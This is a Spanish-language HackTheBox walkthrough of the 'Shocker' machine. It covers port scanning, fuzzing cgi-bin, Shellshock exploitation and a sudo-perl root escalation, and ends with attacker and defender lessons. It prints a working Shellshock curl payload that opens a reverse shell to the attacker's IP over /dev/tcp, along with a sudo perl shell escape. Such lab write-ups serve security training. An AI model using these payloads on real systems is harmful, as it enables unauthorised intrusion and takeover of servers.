# Shocker — HackTheBox

<img src="../../../img/writeups/hackthebox-facil-shocker.svg" width="100%" alt="Shocker">

**Dificultad:** Fácil | **SO:** Linux | **Fecha:** 28/12/2026 | **Autor:** krinoxx | **Plataforma:** [Shocker (HackTheBox)](https://app.hackthebox.com/machines/Shocker)

Máquina fácil de HackTheBox que gira en torno a **Shellshock** (CVE-2014-6271), una vulnerabilidad clásica en Bash explotable a través de un script CGI en Apache. El acceso inicial se consigue inyectando un comando en la cabecera `User-Agent` de una petición HTTP contra un script bash expuesto en `/cgi-bin/`, obteniendo así una shell como el usuario `shelly`. La escalada a `root` es inmediata gracias a un permiso `sudo` mal configurado que permite ejecutar `/usr/bin/perl` sin contraseña.

> 🔴 Esta máquina se resolvió en directo en Twitch: **[twitch.tv/krinoxx3](https://twitch.tv/krinoxx3)**. Sígueme para no perderte los próximos directos resolviendo máquinas.
>
> 🎥 Vídeo completo en YouTube: **[Shocker — de cero a root](https://youtu.be/8hzSnZHj5jE)**.

## Índice
- [Reconocimiento](#reconocimiento)
- [Enumeración web](#enumeración-web)
- [Acceso inicial](#acceso-inicial)
- [Escalada de privilegios](#escalada-de-privilegios)
- [Lecciones aprendidas](#lecciones-aprendidas)
  - [Desde el punto de vista del atacante](#desde-el-punto-de-vista-del-atacante)
  - [Desde el punto de vista del defensor](#desde-el-punto-de-vista-del-defensor)

---

## Reconocimiento

Se lanza un escaneo rápido de todos los puertos TCP con Nmap, con descubrimiento de host desactivado (`-Pn`, ya que en HTB el ping suele estar filtrado), sin resolución de DNS (`-n`) y a ritmo alto (`--min-rate 5000`), guardando la salida en formato "grepable" (`-oG allPorts`).

#### Captura 01 — nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn contra todos los puertos TCP

<img src="capturas/01-nmap-allports.png" width="100%">

```
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.8.139 -oG allPorts
```

Aparecen solo dos puertos abiertos: **80/tcp** (web) y **2222/tcp** (SSH, en un puerto no estándar). Con esa información se lanza un escaneo de versiones y scripts por defecto (`-sCV`) dirigido únicamente a esos dos puertos.

#### Captura 02 — nmap -sCV dirigido a los puertos 80 y 2222

<img src="capturas/02-nmap-targeted.png" width="100%">

```
nmap -sCV -p80,2222 10.129.8.139 -oN targeted
```

El resultado confirma **Apache httpd 2.4.18 (Ubuntu)** en el puerto 80 y **OpenSSH 7.2p2 Ubuntu 4ubuntu2.2** en el 2222. Al ser Ubuntu con esas versiones (2016), es un entorno candidato a la vulnerabilidad Shellshock de Bash, que afecta a los CGI de Apache que invocan `/bin/bash`.

## Enumeración web

Al visitar la raíz del sitio solo aparece una página estática de adorno, sin pistas evidentes.

#### Captura 03 — Página principal del sitio, sin contenido relevante ("Don't Bug Me!")

<img src="capturas/03-web-root.png" width="100%">

Dado que no hay nada más en la raíz, se enumeran rutas dentro de `cgi-bin/`, directorio clásico de Apache donde se alojan scripts ejecutables (shell, Perl, CGI), con `ffuf` y extensiones típicas de script.

#### Captura 04 — ffuf contra /cgi-bin/FUZZ con extensiones .sh, .cgi y .pl

<img src="capturas/04-ffuf-cmd.png" width="100%">

```
ffuf -u http://10.129.8.139/cgi-bin/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -e .sh,.cgi,.pl
```

El fuzzing encuentra un archivo accesible con código 200: `user.sh`. Al ser un script `.sh` ejecutado como CGI por Apache, es el candidato perfecto para probar Shellshock.

#### Captura 05 — Resultado de ffuf: user.sh responde con estado 200

<img src="capturas/05-ffuf-result.png" width="100%">

## Acceso inicial

Shellshock (CVE-2014-6271) permite inyectar comandos a través de cualquier variable de entorno que Bash interprete, aprovechando que versiones vulnerables de Bash ejecutan código situado después de la definición de una función dentro de dicha variable. Apache, al ejecutar un script CGI, traduce cabeceras HTTP (como `User-Agent`) en variables de entorno, por lo que basta con mandar una cabecera maliciosa para que el servidor ejecute comandos arbitrarios.

Se prepara una petición con `curl` cuya cabecera `User-Agent` contiene la carga de Shellshock (`() { :; };`) seguida del comando a ejecutar: lanzar una bash interactiva que se conecta de vuelta a una shell en escucha con `nc` en el puerto 443.

#### Captura 06 — curl contra /cgi-bin/user.sh con la cabecera User-Agent maliciosa de Shellshock

<img src="capturas/06-curl-shellshock.png" width="100%">

```
nc -nlvp 443
```

```
curl -s http://10.129.8.139/cgi-bin/user.sh -H "User-Agent: () { :; }; echo; /bin/bash -c '/bin/bash -i >& /dev/tcp/10.10.15.114/443 0>&1'"
```

En cuanto se lanza la petición, el listener recibe la conexión y se confirma el acceso como el usuario `shelly`.

#### Captura 07 — Conexión recibida en el listener de nc y whoami confirmando el usuario shelly

<img src="capturas/07-reverse-shell-whoami.png" width="100%">

```
nc -nlvp 443
whoami
```

## Escalada de privilegios

Con la shell como `shelly` se comprueban los privilegios de sudo del usuario con `sudo -l`.

#### Captura 08 — sudo -l: shelly puede ejecutar /usr/bin/perl como root sin contraseña

<img src="capturas/08-sudo-l.png" width="100%">

```
sudo -l
```

La salida muestra que `shelly` puede ejecutar `/usr/bin/perl` como `root` sin necesidad de contraseña (`NOPASSWD`). Perl permite ejecutar comandos del sistema con la función `exec`, así que basta con invocarlo a través de `sudo` para obtener una shell como root.

#### Captura 09 — perl -e 'exec "/bin/sh"' ejecutado primero sin sudo (sigue siendo shelly) y luego con sudo (pasa a ser root)

<img src="capturas/09-perl-root.png" width="100%">

```
perl -e 'exec "/bin/sh"'
whoami

sudo perl -e 'exec "/bin/sh"'
whoami
```

El primer `perl -e 'exec "/bin/sh"'` (sin `sudo`) solo confirma que sigue siendo `shelly`; al anteponer `sudo`, la shell resultante se ejecuta como `root`, completando la máquina.

## Lecciones aprendidas

### Desde el punto de vista del atacante

- Un escaneo de puertos sin descubrimiento de host (`-Pn`) es imprescindible en HTB, donde el ICMP suele estar bloqueado y un escaneo "normal" marcaría el host como caído.
- Cuando el único servicio web no muestra nada interesante en la raíz, hay que fuzzear directorios típicos de la tecnología detectada; en un Apache clásico, `cgi-bin/` es una ruta obligada a probar.
- Encontrar un script `.sh` servido como CGI por Apache en un sistema Linux antiguo (Ubuntu 2016) es una señal clara para probar Shellshock, ya que cualquier CGI que invoque Bash es vulnerable si la versión del sistema no está parcheada.
- La cabecera `User-Agent` es un vector habitual para Shellshock porque Apache la traduce directamente en una variable de entorno visible para el script CGI.
- Antes de lanzar la carga, hay que tener el listener (`nc -nlvp <puerto>`) ya escuchando, porque la ejecución es inmediata en cuanto el servidor procesa la petición.
- Tras obtener una shell, `sudo -l` es el primer comando a ejecutar: revela de forma directa los binarios que el usuario puede lanzar como root, sin necesidad de buscar exploits más complejos.
- Perl (como muchos otros intérpretes: Python, awk, find, vim...) puede invocarse con `sudo` para escapar directamente a una shell con los privilegios del usuario que lo ejecuta, en este caso root.

### Desde el punto de vista del defensor

- Mantener Bash actualizado es la mitigación directa de Shellshock (CVE-2014-6271 y variantes relacionadas); en 2026 cualquier sistema con esa vulnerabilidad lleva años sin parchear.
- Evitar que Apache ejecute scripts Bash como CGI siempre que sea posible, usando lenguajes y configuraciones que no dependan de invocar un shell del sistema para procesar peticiones.
- Revisar y restringir las entradas de `sudoers`: permitir `NOPASSWD` sobre intérpretes de propósito general (`perl`, `python`, `awk`...) equivale a dar acceso root directo, ya que todos permiten ejecutar comandos del sistema.
- Aplicar el principio de mínimo privilegio: si `shelly` necesita ejecutar Perl para una tarea concreta, restringir sudo a un script específico y no al intérprete completo.
- Monitorizar los logs de Apache en busca de cabeceras `User-Agent` (u otras cabeceras) con el patrón `() { ... }`, firma inequívoca de un intento de explotación de Shellshock.

---

*Writeup educativo en entorno controlado.*
